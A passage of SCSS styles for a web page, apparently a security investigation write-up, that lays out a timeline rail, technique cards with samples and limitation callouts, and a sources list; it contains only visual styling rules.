    border-radius: 6px;
    background: var(--vx-ink-05);
    color: var(--vx-ink);
    word-break: break-all;
}

.affected-list { max-height: 240px; }

// ── Reconstructed investigation ─────────────────────────────────────────────
.invest {
    margin-top: 32px;
    position: relative;
    padding-left: 26px;
    border-left: 2px solid mk.$hair;
    display: flex;
    flex-direction: column;
    gap: 24px;
}

.invest-item { position: relative; }

.invest-head {
    display: flex;
    align-items: baseline;
    gap: 12px;
    margin-bottom: 8px;
}

.mk-prose .invest-title {
    font-family: mk.$display;
    font-size: 28px;
    font-weight: 400;
    line-height: 1.15;
    color: var(--vx-ink);
    margin: 0;
}

.invest-body {
    font-size: 16px;
    line-height: 1.7;
    color: var(--vx-fg-muted);
    margin: 0;
}

.invest-n {
    flex-shrink: 0;
    font-family: mk.$mono;
    font-size: 12px;
    color: mk.$mint-on-light;
    background: color-mix(in srgb, var(--vx-mint-strong) 10%, transparent);
    border-radius: 6px;
    padding: 2px 8px;
    line-height: 1.6;
    transform: translateY(-3px);
}

// Beat marker on the timeline rail
.invest-beat::before {
    content: '';
    position: absolute;
    left: -33px;
    top: 12px;
    width: 10px;
    height: 10px;
    border-radius: 999px;
    background: var(--vx-mint-strong);
    box-shadow: 0 0 0 4px var(--vx-cream);
}

// Asides are a side note off the main trail
.invest-aside {
    margin-left: 4px;
    border: 1px dashed mk.$hair;
    border-radius: 12px;
    padding: 16px 20px;
    background: var(--vx-white);

    .mk-prose & .invest-title { font-size: 22px; }
    .invest-body { font-size: 15px; }
}

.invest-aside::before {
    content: '';
    position: absolute;
    left: -32px;
    top: 22px;
    width: 8px;
    height: 8px;
    border-radius: 999px;
    background: var(--vx-cream);
    border: 2px solid mk.ink(45%);
}

.invest-tag {
    flex-shrink: 0;
    font-family: mk.$mono;
    font-size: 11px;
    text-transform: uppercase;
    letter-spacing: 0.12em;
    color: var(--vx-fg-muted);
    border: 1px solid mk.$hair;
    border-radius: 6px;
    padding: 2px 7px;
    line-height: 1.5;
    transform: translateY(-3px);
}

// ── Technique deep-dives ────────────────────────────────────────────────────
.phase-label {
    font-family: mk.$display;
    font-weight: 400;
    font-size: 28px;
    line-height: 1.15;
    color: var(--vx-ink);
    border-bottom: 1px solid mk.$hair;
    padding-bottom: 10px;
    margin: 0 0 20px;

    &.mt-10 { margin-top: 48px; }
}

.tech-grid {
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(340px, 1fr));
    gap: 20px;

    @media (max-width: mk.$bp-sm) { grid-template-columns: minmax(0, 1fr); }
}

.tech-card {
    border-radius: 14px;
    padding: 22px;
    border: 1px solid mk.$hair-soft;
    background: var(--vx-white);
    display: flex;
    flex-direction: column;
}

.tech-head {
    display: flex;
    align-items: center;
    flex-wrap: wrap;
    gap: 10px;
    margin-bottom: 10px;
}

.tech-title { font-weight: 600; font-size: 17px; color: var(--vx-ink); }
.tech-mech { font-size: 14px; line-height: 1.6; color: var(--vx-fg-muted); margin-bottom: 12px; }

.tech-tag {
    display: block;
    font-family: mk.$mono;
    font-size: 11px;
    text-transform: uppercase;
    letter-spacing: 0.12em;
    color: mk.$mint-on-light;
    margin-bottom: 5px;
}

.tech-caught { font-size: 14px; line-height: 1.6; color: var(--vx-ink); margin-bottom: 12px; }

.tech-samples {
    display: flex;
    flex-wrap: wrap;
    gap: 6px;
    align-items: baseline;
    margin-bottom: 12px;

    .tech-tag { width: 100%; }
}

// A known weakness: amber wash with the alert glyph, never colour alone.
.tech-limit {
    display: flex;
    align-items: flex-start;
    font-size: 13px;
    line-height: 1.5;
    color: var(--vx-ink);
    background: color-mix(in srgb, var(--vx-sand-amber) 14%, transparent);
    border-radius: 10px;
    padding: 8px 10px;
    margin-bottom: 12px;
}

.tech-src {
    margin-top: auto;
    font-family: mk.$mono;
    font-size: 12px;
    color: mk.$mint-on-light;
    text-decoration: none;

    &:hover { color: var(--vx-ink); }
}

// ── Limitations and sources ─────────────────────────────────────────────────
.mk-prose .limit-list {
    list-style: none;
    padding: 0;
    margin: 0;

    li {
        position: relative;
        padding: 14px 0 14px 28px;
        margin: 0;
        font-size: 16px;
        line-height: 1.7;
        color: var(--vx-fg-muted);
        border-bottom: 1px solid mk.$hair-soft;

        &::before {
            content: '';
            position: absolute;
            left: 0;
            top: 27px;
            width: 14px;
            height: 2px;
            background: mk.$mint-on-light;
        }

        strong { color: var(--vx-ink); }
    }
}

.source-box {
    margin-top: 28px;
    border: 1px solid mk.$hair-soft;
    border-radius: 12px;
    padding: 18px 20px;
    background: var(--vx-white);
}

.source-box-title {
    font-family: mk.$mono;
    font-size: 12px;
    text-transform: uppercase;
    letter-spacing: 0.12em;
    color: mk.$mint-on-light;
    margin-bottom: 10px;
}

.mk-prose .source-list {
    list-style: none;
    padding: 0;
    margin: 0;

    li { padding: 4px 0; margin: 0; font-size: 15px; }
}
</style>
